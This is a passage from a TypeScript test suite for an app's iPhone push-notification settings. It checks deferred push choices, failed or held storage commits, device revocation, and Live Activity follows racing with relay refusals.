// keeps what the event said, and the choice is made in a turn of its own.

{
	// With the real broadcast: the app has the event before anything is chosen for the phones.
	const order: string[] = [];
	const held: (() => void)[] = [];
	const kept = keepForTheChoice({ needs: () => order.push("chosen"), limits: () => order.push("chosen"), log: () => {} }, (run) => void held.push(run));
	broadcastWatchers.add(kept.keep);
	const client = {
		socket: {
			write: (line: string) => order.push(`written ${JSON.parse(line).event}`),
			destroyed: false,
			destroy: () => {},
		},
		subscriptions: new Map(),
		shown: new Set(),
	} as unknown as Client;
	clients.add(client);
	try {
		broadcast({ event: "needs", items: [] });
		assert.deepEqual(order, ["written needs"], "the event is written to the client before anything is kept for the choice");
	} finally {
		clients.delete(client);
		broadcastWatchers.delete(kept.keep);
	}
	assert.equal(held.length, 1, "and the choice waits for its own turn");
	held[0]!();
	assert.deepEqual(order, ["written needs", "chosen"], "which comes after the event has gone out");
	step("a broadcast event is written to the app before what to push is chosen");
}

{
	const { pushes, state, sentOf } = world();
	const side = { sideChat: { projectId: "p1" } };
	state.library.set(2, side);
	state.library.set(3, { ...side, deleted: true });
	const held: (() => void)[] = [];
	const kept = keepForTheChoice({ needs: () => {}, limits: (notices) => pushes.limits(notices), log: assert.fail }, (run) => void held.push(run));
	const notice = { id: "side-limit", name: "Provider", plan: null, label: "", stage: "reached", reachedAt: state.clock };
	const runs = [{ conversationId: 2, rootConversationId: 2 }, { conversationId: 4, rootConversationId: 3 }];
	kept.keep({ event: "limits", notices: [{ ...notice, runs, waiting: 2 }, {
		...notice, id: "mixed-limit", runs: [...runs, { conversationId: 1, rootConversationId: 1 }], waiting: 3,
	}] });
	state.library.set(2, { ...side, archivedAt: state.clock });
	held[0]!();
	assert.equal(sentOf("alert").length, 1, "no alert at all for a limit reached only by side chats");
	assert.match(JSON.stringify(sentOf("alert")[0]), /1 run waits/, "neither the put-away side chat nor the run with a deleted side chat as root counts");
	step("limit pushes never count side chat runs, even put away between the notice and the deferred choice");
}

{
	// Two `needs` events and one `limits` before the deferred turn: one call of each, with the latest whole list.
	const given: [string, readonly unknown[]][] = [];
	const logged: string[] = [];
	const held: (() => void)[] = [];
	const kept = keepForTheChoice(
		{
			needs: (items) => {
				given.push(["needs", items]);
				if (items.length === 2) throw new Error("the Inbox could not be read");
			},
			limits: (notices) => given.push(["limits", notices]),
			log: (text) => logged.push(text),
		},
		(run) => void held.push(run),
	);
	const one = need();
	const two = need();
	const latest = [one, two];
	const notice = { id: "anthropic:5h", name: "Anthropic", plan: null, label: "", stage: "reached" as const, reachedAt: 1 };
	kept.keep({ event: "needs", items: [one] });
	kept.keep({ event: "limits", notices: [notice] });
	kept.keep({ event: "needs", items: latest });
	assert.equal(given.length, 0, "nothing is chosen before the deferred turn runs");
	assert.equal(held.length, 1, "one turn is deferred, not one for each event");
	held[0]!();
	assert.deepEqual(given.map(([what, kept]) => [what, kept.length]), [["needs", 2], ["limits", 1]], "one call of each, with the second needs event's items");
	assert.equal(given[0]![1], latest, "the whole latest list, not the earlier one");
	assert.deepEqual(logged, ["pushes: what to push could not be chosen: the Inbox could not be read"], "a fault in the one is logged, and the other is still given");
	// Stopped: nothing of what came before is given, not even when the deferred turn runs all the same.
	kept.keep({ event: "needs", items: [one] });
	kept.stop();
	held.at(-1)!();
	assert.deepEqual(given.map(([what, kept]) => [what, kept.length]), [["needs", 2], ["limits", 1]], "nothing is given after stopping");
	step("what an event keeps for the choice is given once in a turn of its own, the latest whole list of each kind, one fault logged and the other still given, and nothing after stopping");
}

// ---- A device's own settings when the Mac's store fails (#1254)
//
// iphone.md 4.2: a phone's change that meets the Mac's failed store, at its commit or before, is told "Your Mac could not
// save this.", which deviceRequest (remote.ts) answers only for a handler that rejects with the store's own error
// (deviceRequestRefusal); one that resolves is answered `{ result }` and logged done. 7.1: the settings are kept in
// pi2.devicePushes. Here the feature's own wired handlers (`devicePushes`), with the devices' record read by
// `wireDevices`, on a real pi-durable Harness whose memory storage fails its commits when told, as a SQLite commit can,
// or holds them until let go: the first failure is the storage's own, and the Session then fails every commit and read
// after it (SessionFailed). deviceRequest itself is not run: it needs a session, which only an attach through pi² Remote
// makes. A change the store did not keep leaves the choice's memory, what is owed and the Live Activities as they were.

/** A memory store that fails its commits when told, and keeps what it holds when the failed Session closes it, as a file does. */
class FailingStorage extends MemoryStorage {
	failing = false;
	/**
	 * The next commit is stored, its receipts given, and then throws: pi-durable publishes it, durable, and still rejects it
	 * with the store's error (its spec's 10.1), failing the Session, as a commit can be stored and still refused.
	 */
	storedThenRefused = false;
	commits = 0;
	#held: Promise<void> | null = null;
	/** Holds every commit from now, before it is written, until the function given back is called. */
	hold(): () => void {
		let release = () => {};
		this.#held = new Promise((resolve) => (release = resolve));
		return () => {
			this.#held = null;
			release();
		};
	}
	override async commit(...args: Parameters<MemoryStorage["commit"]>): ReturnType<MemoryStorage["commit"]> {
		this.commits += 1;
		if (this.#held !== null) await this.#held;
		if (this.failing) throw new Error("synthetic commit failure, for a device's push settings (#1254)");
		if (!this.storedThenRefused) return super.commit(...args);
		this.storedThenRefused = false;
		await super.commit(...args);
		throw new Error("synthetic commit failure after the commit was stored, for a device's push settings (#1254)");
	}
	override async close(): Promise<void> {}
}

const ACTIVITY = "AAAAAAAAAAAAAAAAAAAAAA";
const STORED_ACTIVITY = "BBBBBBBBBBBBBBBBBBBBBA";
const turn = () => new Promise<void>((resolve) => setImmediate(resolve));

/** An activity no device follows: stopping it changes nothing, and is answered in turn after every save asked before it. */
const NEVER_FOLLOWED = "CCCCCCCCCCCCCCCCCCCCCA";
const ALL_ON = { needs: true, limits: true, answers: true, quiet: [], follows: [] };

/** dev_a and dev_b paired, project p1, the settings `stored`; the feature started on them, pi² Remote not running until told. */
async function onAFailingStore(stored: Record<string, PushSettings> = {}) {
	const lines: string[] = [];
	const log = (...parts: unknown[]) => void lines.push(parts.map((part) => (part instanceof Error ? `${part.name}: ${part.message}` : String(part))).join(" "));
	const storage = markStorageCommits(new FailingStorage(), log);
	const open = (readOnly: boolean) => Harness.open(storage, { registry: createRegistry(), models: createModels(), readOnly }, storeContext);
	const harness = await open(false);
	const at = Date.now();
	await harness.commit(async (tx) => {
		const record = await tx.doc(Devices);
		record.remote = { on: true, relay: true, home: true, direct: false, preview: true };
		record.devices = ["dev_a", "dev_b"].map((id) => ({
			id, name: "iPhone", model: "iPhone", system: "iOS", deviceKey: `${id}-key`, presenceKey: null, pendingPresenceKey: null, channelKey: `${id}-channel`,
			recordKey: `${id}-record`, attestKeyId: "", build: "1", suspendedAt: null, pairedAt: at, lastSeenAt: at, lastPath: "relay" as const, revokedAt: null,
		}));
		const projects = await tx.doc(Projects);
		projects.projects = { p1: { id: "p1", name: "Pi Squared", folder: null, createdAt: at } } as unknown as typeof projects.projects;
		(await tx.doc(DevicePushes)).devices = structuredClone(stored);
	}, storeContext);
	await wireDevices({ harness, context: storeContext, log, release: false, names: { conversation: () => undefined, project: () => undefined } });
	const engine = {
		harness: () => harness, context: () => storeContext, log, broadcast: () => {}, agents: () => ({}),
		library: () => ({ conversations: { 1: { projectId: "p1" } } }),
	} as unknown as Engine;
	const host = { inbox: { get: () => undefined, list: () => [] } } as unknown as Host;
	projectsFeature(host, engine);
	await reloadProjects();
	const sent: Push[] = [];
	const hooks = { ...remoteHooks };
	const state = { running: false, failAtRevocation: false };
	Object.assign(remoteHooks, {
		helper: () => ({ running: state.running, stoppedInLastHour: 0 }),
		toHelper: (event: Record<string, unknown>) => void (event.kind === "push" && sent.push(event.push as Push)),
		// Called in a revocation once its record is stored, before the watchers hear of it: the store fails from there.
		changed: () => void (state.failAtRevocation && (storage.failing = true)),
	});
	const feature = devicePushes(host, engine);
	await feature.start!();
	return {
		storage, state, sent, lines, feature,
		/** `device`'s request to the wired handler, dev_a's unless named: its answer, or what it was refused with. */
		call(method: "pushes.set" | "pushes.follow", params: Record<string, unknown>, device = "dev_a") {
			const phone = { device: { id: device, session: `s-1254-${device}` } } as unknown as Client;
			const answer = feature.handlers![method]!(params, phone).then(
				(result) => ({ result: result as ReturnType<Pushes["settings"]>, error: undefined }),
				(error: unknown) => ({ result: undefined, error }),
			);
			return { answer };
		},
		/** Waits, a turn at a time and not for a time, until `check` holds; whether it did. */
		async until(check: () => boolean): Promise<boolean> {
			for (let turns = 0; turns < 1000; turns++) {
				if (check()) return true;
				await turn();
			}
			return check();
		},
		/** Waits for engine.log to say, after line `from`, a line that begins `words`. */
		async said(from: number, words = "pushes: the devices' settings could not be saved:"): Promise<string | undefined> {
			await this.until(() => lines.slice(from).some((line) => line.startsWith(words)));
			return lines.slice(from).find((line) => line.startsWith(words));
		},
		/** Every save asked so far has been tried: a change that changes nothing, which waits its turn after them. Its answer. */
		saved() {
			return this.call("pushes.follow", { activity: NEVER_FOLLOWED, on: false }).answer;
		},
		/** What the next start reads: the settings as stored, through a Harness of its own. */
		async nextStart(): Promise<Record<string, PushSettings>> {
			const fresh = await open(true);
			try {
				return (await fresh.snapshot(DevicePushes, storeContext))?.devices ?? {};
			} finally {
				await fresh.close(storeContext);
			}
		},
		async close() {
			await feature.stopping!();
			Object.assign(remoteHooks, hooks);
			await harness.close(storeContext).catch(() => {});
		},
	};
}

/** Each change the store did not keep: a rejection deviceRequestRefusal reads as the store's. */
const toldUnsaved: { what: string; answer: { result: unknown; error: unknown } }[] = [];
const activityPushes = (pushes: Push[], activity: string) => pushes.filter((push): push is Extract<Push, { kind: "activity" }> => push.kind === "activity" && push.activity === activity);

{
	const store = await onAFailingStore();
	try {
		// A read: `pushes.set` with nothing, the Reading row's (answers.ts). It writes nothing, on a healthy store or a failed one.
		const commitsBefore = store.storage.commits;
		assert.deepEqual((await store.call("pushes.set", {}).answer).result, ALL_ON);
		assert.equal(store.storage.commits, commitsBefore, "a read tries no commit");
		// An item comes while pi² Remote is not running: owed to dev_a.
		broadcast({ event: "needs", items: [] });
		await turn();
		const waiting = need();
		broadcast({ event: "needs", items: [waiting] });
		await turn();
		// The store fails at this change's own commit.
		store.storage.failing = true;
		const from = store.lines.length;
		const offAnswer = await store.call("pushes.set", { needs: false }).answer;
		toldUnsaved.push({ what: "pushes.set { needs: false }, the store failing at its commit", answer: offAnswer });
		assert.ok(isStorageCommitFailure(offAnswer.error), "refused with the store's own error, from its own commit");
		assert.ok(store.lines.slice(from).some((line) => line.startsWith("storage: a commit could not be written:")), "which the store said itself");
		assert.ok(!store.lines.slice(from).some((line) => line.startsWith("pushes:")), "and nothing said it again as if after an answer");
		// What the choice holds now. Owner's decision (#1254): a switch turned off silences this Mac at once, even when its
		// write is refused, which the answer still says; the next start reads the store as it was until a write keeps it.
		const commitsNow = store.storage.commits;
		const memory = await store.call("pushes.set", {}).answer;
		assert.equal(memory.error, undefined, "a read answers from memory on the failed Session");
		assert.equal(store.storage.commits, commitsNow, "and tries no commit");
		assert.deepEqual(memory.result, { ...ALL_ON, needs: false }, "the switch turned off is off in memory, though the store did not keep it");
		assert.deepEqual(await store.nextStart(), {}, "and not read at the next start");
		// What was owed while needs were on goes no more.
		store.state.running = true;
		choice!.flush();
		assert.deepEqual(alerts(store.sent).filter((push) => push.device === "dev_a"), [], "the owed alert does not go");
		// The Session has failed since: a change met at once by SessionFailed. Mixed, it silences what it turns off alone.
		const limitsAnswer = await store.call("pushes.set", { needs: true, limits: false }).answer;
		toldUnsaved.push({ what: "pushes.set { needs: true, limits: false }, on a Session failed before it", answer: limitsAnswer });
		assert.ok(limitsAnswer.error instanceof SessionFailed, "refused with the failed Session's own error");
		assert.deepEqual((await store.call("pushes.set", {}).answer).result, { ...ALL_ON, needs: false, limits: false }, "limits off at once, needs not turned on");
		broadcast({ event: "needs", items: [waiting, need()] });
		await turn();
		assert.deepEqual(alerts(store.sent).filter((push) => push.device === "dev_a"), [], "nor is a new item alerted");
		assert.deepEqual(await store.nextStart(), {});
		step("a device's switch the store did not keep, at its commit or on the failed Session: refused with the store's error, off in memory at once and nothing owed or new goes, the store as it was, and of a mixed one only what it turns off; a read answers from memory");
	} finally {
		await store.close();
	}
}

{
	// A follow stored in a project no longer listed, which `pushes.follow` off still takes away; then one followed anew.
	const since = Date.now();
	const store = await onAFailingStore({ dev_a: { needs: true, limits: true, answers: true, quiet: [], follows: [{ projectId: "p9", activity: STORED_ACTIVITY, since }] } });
	try {
		store.storage.failing = true;
		const stopAnswer = await store.call("pushes.follow", { activity: STORED_ACTIVITY, on: false }).answer;
		toldUnsaved.push({ what: "pushes.follow off, the store failing at its commit", answer: stopAnswer });
		assert.ok(isStorageCommitFailure(stopAnswer.error), "refused with the store's own error, from its own commit");
		const startAnswer = await store.call("pushes.follow", { projectId: "p1", activity: ACTIVITY, on: true }).answer;
		toldUnsaved.push({ what: "pushes.follow on, on a Session failed before it", answer: startAnswer });
		assert.ok(startAnswer.error instanceof SessionFailed, "refused with the failed Session's own error");
		const stored = [{ projectId: "p9", activity: STORED_ACTIVITY }];
		// Owner's decision (#1254): the stop silences at once though refused; the new follow waits for a write that failed.
		assert.deepEqual((await store.call("pushes.set", {}).answer).result?.follows, [], "the stop let the follow go in memory, and the new one is not followed");
		assert.deepEqual((await store.nextStart()).dev_a?.follows, [{ ...stored[0], since }], "the store still holds the one stopped");
		// Stopping an activity not followed would change nothing; but the store's last write was refused, and a refused write
		// can be stored all the same, so the stop is written, and refused by the failed Session before it reaches the store.
		const commitsNow = store.storage.commits;
		const never = await store.saved();
		toldUnsaved.push({ what: "pushes.follow off of an activity not followed, after a refused write", answer: never });
		assert.ok(never.error instanceof SessionFailed, "refused with the failed Session's own error");
		assert.equal(store.storage.commits, commitsNow, "which reaches no store");
		// The project's numbers change with pi² Remote running: the follow the store never kept is not pushed to.
		store.state.running = true;
		store.feature.runsChanged!(new Set([1]));
		assert.deepEqual(activityPushes(store.sent, ACTIVITY), [], "no Live Activity push for a follow the store did not keep");
		step("a Live Activity followed or stopped that the store did not keep: refused with the store's error, the stop let go in memory at once, the new follow not made, and nothing pushed to it");
	} finally {
		await store.close();
	}
}

{
	// A revocation stored, then the store failing before the device's settings are dropped from it.
	const since = Date.now();
	const store = await onAFailingStore({ dev_a: { needs: false, limits: true, answers: true, quiet: ["p1"], follows: [{ projectId: "p1", activity: ACTIVITY, since }] } });
	try {
		store.state.failAtRevocation = true;
		const from = store.lines.length;
		const mac = { socket: { destroyed: false, write: () => true } } as unknown as Client;
		await deviceRequests["devices.revoke"]!({ device: "dev_a" }, mac);
		assert.equal(store.storage.failing, true, "the store failed inside the revocation, after its record was stored");
		assert.ok((await store.said(from)) !== undefined, "the revoked device's settings could not be dropped from the store, said in engine.log");
		assert.deepEqual(choice!.settings("dev_a"), { needs: true, limits: true, answers: true, quiet: [], follows: [] }, "its settings are gone from memory");
		const asked = await store.call("pushes.set", { needs: true }).answer;
		assert.match(String(asked.error), /Only a paired device/, "and the revoked device's own request is refused");
		store.state.running = true;
		store.feature.runsChanged!(new Set([1]));
		assert.deepEqual(store.sent, [], "nothing is pushed to it");
		step("a device revoked while its settings cannot be dropped from the store: dropped from memory, refused, and pushed nothing");
	} finally {
		await store.close();
	}
}

{
	// A healthy store whose commits are held: what a change does waits for its own commit, and nothing undoes another's.
	const stored = { dev_a: { ...ALL_ON, needs: false }, dev_b: { ...ALL_ON, limits: false } };
	const store = await onAFailingStore(stored);
	try {
		store.state.running = true;
		broadcast({ event: "needs", items: [] });
		await turn();
		const release = store.storage.hold();
		const commitsBefore = store.storage.commits;
		const on = store.call("pushes.set", { needs: true });
		const follow = store.call("pushes.follow", { projectId: "p1", activity: ACTIVITY, on: true });
		assert.ok(await store.until(() => store.storage.commits > commitsBefore), "the first change's commit is held");
		// Meanwhile: an item comes, p1 gets busy, and another device's settings are dropped, a save asked of its own.
		const early = need();
		broadcast({ event: "needs", items: [early] });
		await turn();
		store.feature.runsChanged!(new Set([1]));
		choice!.forget("dev_b");
		assert.deepEqual(choice!.settings("dev_a"), { ...ALL_ON, needs: false }, "memory waits for the commits");
		assert.deepEqual(alerts(store.sent).filter((push) => push.device === "dev_a"), [], "no alert for a switch turned on and not yet saved");
		assert.deepEqual(activityPushes(store.sent, ACTIVITY), [], "no Live Activity push for a follow not yet saved");
		release();
		const [onAnswer, followAnswer] = await Promise.all([on.answer, follow.answer]);
		assert.equal(onAnswer.error, undefined);
		assert.equal(followAnswer.error, undefined);
		const kept = { ...ALL_ON, follows: [{ projectId: "p1", activity: ACTIVITY }] };
		assert.deepEqual(onAnswer.result, { ...ALL_ON }, "each answered once its own commit is written");
		assert.deepEqual(followAnswer.result, kept);
		assert.deepEqual(choice!.settings("dev_a"), kept);
		await store.saved();
		const next = await store.nextStart();
		assert.deepEqual(Object.keys(next), ["dev_a"], "the other device's save, asked while the changes waited, wrote the settings as they were at its turn");
		assert.deepEqual({ ...next.dev_a, follows: next.dev_a!.follows.map(({ projectId, activity }) => ({ projectId, activity })) }, kept);
		// From here what is now on works: a later item is alerted, the one before is not, and the project's numbers go.
		const later = need();
		broadcast({ event: "needs", items: [early, later] });
		await turn();
		assert.deepEqual(alerts(store.sent).filter((push) => push.device === "dev_a").map((push) => push.body.need), [later.id]);
		assert.deepEqual(activityPushes(store.sent, ACTIVITY).map((push) => [push.event, push.state.working, push.state.needs]), [["update", 1, 2]]);
		// A device revoked while its change is being written: refused, and nothing of it put back, in memory or the store.
		const hold = store.storage.hold();
		const commitsNow = store.storage.commits;
		const off = store.call("pushes.set", { needs: false });
		assert.ok(await store.until(() => store.storage.commits > commitsNow));
		choice!.forget("dev_a");
		hold();
		assert.match(String((await off.answer).error), /Only a paired device/);
		assert.deepEqual(choice!.settings("dev_a"), ALL_ON, "its settings stay gone from memory");
		await store.saved();
		assert.deepEqual(await store.nextStart(), {}, "and from the store");
		step("a device's change answered once its own commit is written, in turn with every save: nothing pushed or followed before, another's save not undone by it nor it by another's, and a revocation meanwhile never undone");
	} finally {
		await store.close();
	}
}

{
	// A device's first change ever, nothing of it in memory or the store, revoked while that change's commit is held: the
	// commit writes it, and the revocation, finding no settings in memory to drop, must still write the store without it.
	const store = await onAFailingStore({ dev_b: { ...ALL_ON, limits: false } });
	try {
		const release = store.storage.hold();
		const commitsBefore = store.storage.commits;
		const first = store.call("pushes.set", { needs: false });
		assert.ok(await store.until(() => store.storage.commits > commitsBefore), "the first change's commit is held");
		choice!.forget("dev_a");
		release();
		assert.match(String((await first.answer).error), /Only a paired device/, "the change is refused");
		await store.saved();
		assert.deepEqual(choice!.settings("dev_a"), ALL_ON, "nothing of it is in memory");
		assert.deepEqual(Object.keys(await store.nextStart()), ["dev_b"], "nor in the store, for the next start to read");
		// Neither another device's change nor a save in the background, after it, puts it back.
		assert.equal((await store.call("pushes.set", { answers: false }, "dev_b").answer).error, undefined);
		choice!.set("dev_b", { needs: false });
		await store.saved();
		assert.deepEqual(await store.nextStart(), { dev_b: { ...ALL_ON, needs: false, limits: false, answers: false } });
		step("a device's first change, revoked while its commit is written: refused, and the store written again without it, which no later change or save undoes");
	} finally {
		await store.close();
	}
}

{
	// The same, the engine stopping while the commit is held: the store is written without it before the stop ends.
	const store = await onAFailingStore();
	try {
		const release = store.storage.hold();
		const commitsBefore = store.storage.commits;
		const first = store.call("pushes.follow", { projectId: "p1", activity: ACTIVITY, on: true });
		assert.ok(await store.until(() => store.storage.commits > commitsBefore), "the first change's commit is held");
		choice!.forget("dev_a");
		const stopping = store.feature.stopping!();
		release();
		await stopping;
		assert.match(String((await first.answer).error), /Only a paired device/, "the change is refused");
		assert.deepEqual(await store.nextStart(), {}, "and nothing of it is stored once the engine has stopped");
		step("a device's first change, revoked while its commit is written and the engine stopping: nothing of it stored once stopped");
	} finally {
		await store.close();
	}
}

{
	// The same through the Mac's own revocation, its record stored as the change's commit waits behind it. A guard: the
	// watchers hear of it only once its record is written, after the change is in memory, which forget then drops.
	const store = await onAFailingStore();
	try {
		const release = store.storage.hold();
		const commitsBefore = store.storage.commits;
		const first = store.call("pushes.set", { limits: false });
		assert.ok(await store.until(() => store.storage.commits > commitsBefore), "the first change's commit is held");
		const mac = { socket: { destroyed: false, write: () => true } } as unknown as Client;
		const revoked = deviceRequests["devices.revoke"]!({ device: "dev_a" }, mac);
		release();
		await revoked;
		await first.answer;
		await store.call("pushes.set", { answers: false }, "dev_b").answer;
		assert.deepEqual(choice!.settings("dev_a"), ALL_ON, "nothing of it is in memory");
		assert.deepEqual(await store.nextStart(), { dev_b: { ...ALL_ON, answers: false } }, "nor in the store");
		step("a device's first change, revoked by the Mac while its commit is written: nothing of it kept");
	} finally {
		await store.close();
	}
}

{
	// A phone's new follow, its commit held, and meanwhile the relay's refusal of an idle end puts back the follow that
	// end let go (#1254). The new choice is the one written and answered: it wins, the follow put back gives way to it with
	// its Live Activity, and nothing passes MAX_FOLLOWS, in memory, in the save the refusal asked, or at the next start.
	// The stand-ins write as the engine's feature does: every save in turn (`serial`), the background one with the
	// settings as they are at its turn.
	const id = (n: number) => Buffer.alloc(16, n).toString("base64url");
	const race = async (newProject: string) => {
		const store = { stored: {} as Record<string, PushSettings>, commits: 0, held: null as Promise<void> | null };
		let saving: Promise<unknown> = Promise.resolve();
		const serial = <T>(step: () => Promise<T>): Promise<T> => {
			const run = saving.then(step);
			saving = run.then(
				() => {},
				() => {},
			);
			return run;
		};
		const commit = async (all: Record<string, PushSettings>) => {
			store.commits += 1;
			if (store.held !== null) await store.held;
			store.stored = structuredClone(all);
		};
		const box: { pushes?: Pushes } = {};
		const saved = () => void serial(async () => {
			const all = box.pushes!.all();
			await commit(all);
			box.pushes!.written(all);
		});
		const { state, pushes, later, sentOf } = world({ parts: { serial, commit, saved } });
		box.pushes = pushes;
		const written = () => serial(async () => {});
		for (let n = 1; n <= MAX_FOLLOWS; n++) state.conversations.set(n, { projectId: `p${n}`, chat: false });
		pushes.needs([]);
		pushes.runs(new Set([1, 2, 3, 4, 5]));
		for (let n = 1; n <= MAX_FOLLOWS; n++) await pushes.save("dev_a", "pushes.follow", { projectId: `p${n}`, activity: id(n), on: true });
		// p5 idle: its end goes once idle IDLE_FOR_MS, and the follow is let go.
		pushes.runs(new Set([1, 2, 3, 4]));
		later(IDLE_FOR_MS);
		const end = activityPushes(sentOf("activity"), id(5)).at(-1);
		assert.equal(end?.event, "end", "the idle project's activity ended");
		assert.equal(pushes.settings("dev_a").follows.length, MAX_FOLLOWS - 1, "and is followed no more");
		await written();
		// The phone follows another: room for it now, at its turn, and its commit held.
		let release = () => {};
		store.held = new Promise((resolve) => (release = resolve));
		const commitsBefore = store.commits;
		const answer = pushes.save("dev_a", "pushes.follow", { projectId: newProject, activity: id(6), on: true }).then(
			(result) => ({ result, error: undefined as unknown }),
			(error: unknown) => ({ result: undefined, error }),
		);
		for (let turns = 0; turns < 100 && store.commits === commitsBefore; turns++) await turn();
		assert.equal(store.commits, commitsBefore + 1, "the new follow's commit is held");
		// Meanwhile the relay refuses the end for a while: the follow it let go is put back.
		assert.equal(pushes.refused(end!.id, "push-later"), true);
		assert.ok(pushes.settings("dev_a").follows.some((one) => one.activity === id(5)), "the refusal put the ended follow back");
		store.held = null;
		release();
		const { result, error } = await answer;
		const want = [...[1, 2, 3, 4].map((n) => ({ projectId: `p${n}`, activity: id(n) })), { projectId: newProject, activity: id(6) }];
		assert.equal(error, undefined, "written, so answered as kept: never refused after its commit");
		assert.deepEqual(result?.follows, want, "the new follow wins, and the one put back gives way, not one followed before");
		assert.deepEqual(pushes.settings("dev_a").follows, want, "in memory");
		await written();
		const stored = (store.stored.dev_a?.follows ?? []).map(({ projectId, activity }) => ({ projectId, activity }));
		assert.deepEqual(stored, want, "and in the save the refusal asked, written at its turn");
		const restarted = world();
		restarted.pushes.load(structuredClone(store.stored));
		assert.deepEqual(restarted.pushes.settings("dev_a").follows, want, "which the next start reads");
		// The follow put back is gone with its Live Activity: its end, held a minute, never goes, and the others go on.
		const sentBefore = state.sent.length;
		later(MINUTE);
		pushes.runs(new Set([1, 2, 3]));
		later(MINUTE + IDLE_FOR_MS);
		assert.deepEqual(activityPushes(sentOf("activity", "dev_a", sentBefore), id(5)), [], "nothing more for the follow that gave way");
		assert.ok(activityPushes(sentOf("activity", "dev_a", sentBefore), id(4)).length > 0, "a follow from before goes on");
		assert.ok(pushes.settings("dev_a").follows.length <= MAX_FOLLOWS);
	};
	await race("p6");
	// The same, the new follow for the ended one's own project: one activity a project, so the one put back goes as before.
	await race("p5");
	step("a new follow, its commit held while a refused end puts back the follow it let go: the new one wins, at most MAX_FOLLOWS in memory, in the save asked meanwhile and at the next start");
}

{
	// A push about a Live Activity, and then the phone stops that activity, or follows another for its project, and the
	// change is written: the relay's late refusal of the push is about a follow let go (#1254). It puts nothing back, keeps
	// no numbers for it and makes no second follow of the project, at the cap or under it; what the refusal holds for the
	// device (the relay's hold, the clock) stands. An idle end refused with no such change is still put back and sent again,
	// a follow kept is still sent again after its hold, and a dead token still ends the activity it names.
	const id = (n: number) => Buffer.alloc(16, n).toString("base64url");
	const [A, B, C] = [id(21), id(22), id(23)];
	const lateWorld = (devices = ["dev_a"]) => {
		const store = { stored: {} as Record<string, PushSettings>, failing: false, held: null as Promise<void> | null, commits: 0 };
		let saving: Promise<unknown> = Promise.resolve();
		const serial = <T>(step: () => Promise<T>): Promise<T> => {
			const run = saving.then(step);
			saving = run.then(
				() => {},
				() => {},
			);
			return run;
		};
		const commit = async (all: Record<string, PushSettings>) => {
			store.commits += 1;
			if (store.held !== null) await store.held;
			if (store.failing) throw new Error("synthetic commit failure, for a device's push settings (#1254)");
			store.stored = structuredClone(all);
		};
		const box: { pushes?: Pushes } = {};
		// As the feature's: a refused background save tells the choice it may have been stored (`notWritten`).
		const saved = () =>
			void serial(async () => {
				const all = box.pushes!.all();
				try {
					await commit(all);
				} catch (error) {
					box.pushes!.notWritten();
					throw error;
				}
				box.pushes!.written(all);
			}).catch(() => {});
		const w = world({ devices, parts: { serial, commit, saved } });
		box.pushes = w.pushes;
		for (let n = 1; n <= 6; n++) w.state.conversations.set(n, { projectId: `p${n}`, chat: false });
		w.pushes.needs([]);
		w.pushes.runs(new Set());
		return {
			...w,
			store,
			/** The phone's own `pushes.follow`, answered once its commit is written: its answer, or what refused it. */
			follow: (projectId: string, activity: string, on = true, device = "dev_a") =>
				w.pushes.save(device, "pushes.follow", on ? { projectId, activity, on } : { activity, on }).then(
					(result) => ({ result, error: undefined as unknown }),
					(error: unknown) => ({ result: undefined, error }),
				),
			followed: (device = "dev_a") => w.pushes.settings(device).follows.map(({ projectId, activity }) => `${projectId} ${activity}`),
			kept: (device = "dev_a") => w.pushes.activitiesKept(device),
			written: () => serial(async () => {}),
			stored: (device = "dev_a") => (store.stored[device]?.follows ?? []).map(({ projectId, activity }) => `${projectId} ${activity}`),
			of: (activity: string, from = 0, device = "dev_a") => activityPushes(w.sentOf("activity", device, from), activity),
			/** Waits, a turn at a time, until the store has been asked for one more commit than `before`. */
			async committing(before: number) {
				for (let turns = 0; turns < 100 && store.commits === before; turns++) await turn();
				assert.equal(store.commits, before + 1, "the change's commit is held");
			},
		};
	};
	/** A follow of A on p1, busy, and an update for it handed to pi² Remote, not yet answered. */
	const updated = async () => {
		const t = lateWorld();
		t.pushes.runs(new Set([1]));
		assert.equal((await t.follow("p1", A)).error, undefined);
		t.pushes.needs([need({ projectId: "p1" })]);
		const update = t.of(A).at(-1);
		assert.equal(update?.event, "update", "an update for A went");
		return { t, update: update! };
	};
	/** A follow of A on p1 whose project went idle: its end handed to pi² Remote, and the follow let go. */
	const ended = async () => {
		const t = lateWorld();
		t.pushes.runs(new Set([1]));
		assert.equal((await t.follow("p1", A)).error, undefined);
		t.pushes.runs(new Set());
		t.later(IDLE_FOR_MS);
		const end = t.of(A).at(-1);
		assert.equal(end?.event, "end", "the idle project's activity ended");
		assert.deepEqual(t.followed(), [], "and is followed no more");
		return { t, end: end! };
	};

	{
		// Stopped after an update went: the refusal puts back nothing, and the relay's hold still holds the device's others.
		const { t, update } = await updated();
		assert.equal((await t.follow("p1", A, false)).error, undefined);
		assert.deepEqual([t.followed(), t.kept()], [[], []]);
		assert.equal(t.pushes.refused(update.id, "push-later"), true);
		assert.deepEqual(t.followed(), [], "a late refusal puts back no follow the phone stopped");
		assert.deepEqual(t.kept(), [], "nor keeps numbers for it");
		t.pushes.runs(new Set([1, 2]));
		assert.equal((await t.follow("p2", B)).error, undefined);
		t.pushes.needs([need({ projectId: "p2" })]);
		assert.deepEqual(t.of(B), [], "the relay's minute still holds the device's Live Activities");
		const from = t.state.sent.length;
		t.later(MINUTE);
		assert.deepEqual(t.of(B, from).map((push) => push.event), ["update"], "which go once it ends");
		t.later(2 * MINUTE);
		assert.deepEqual(t.of(A, from), [], "and nothing more for the one stopped");
		await t.written();
		assert.deepEqual(t.stored(), [`p2 ${B}`]);
	}
	{
		// A genuine idle end refused, with no change by the phone: put back, and sent again once the hold ends.
		const { t, end } = await ended();
		assert.equal(t.pushes.refused(end.id, "push-later"), true);
		assert.deepEqual(t.followed(), [`p1 ${A}`], "an end refused is put back, so that it ends when the hold does");
		const from = t.state.sent.length;
		t.later(MINUTE);
		assert.deepEqual(t.of(A, from).map((push) => push.event), ["end"], "and its end goes again");
		assert.deepEqual([t.followed(), t.kept()], [[], []]);
	}
	{
		// A stale end: the phone stopped the activity its end had already let go. The clock's refusal is still remembered.
		const { t, end } = await ended();
		assert.deepEqual((await t.follow("p1", A, false)).result?.follows, []);
		assert.equal(t.pushes.refused(end.id, "clock"), true);
		assert.deepEqual(t.state.clocks, [true], "the Devices page is told of the clock all the same");
		assert.deepEqual([t.followed(), t.kept()], [[], []], "an end the phone stopped since is not put back");
		const from = t.state.sent.length;
		t.later(2 * MINUTE);
		assert.deepEqual(t.of(A, from), [], "nor sent again");
	}
	{
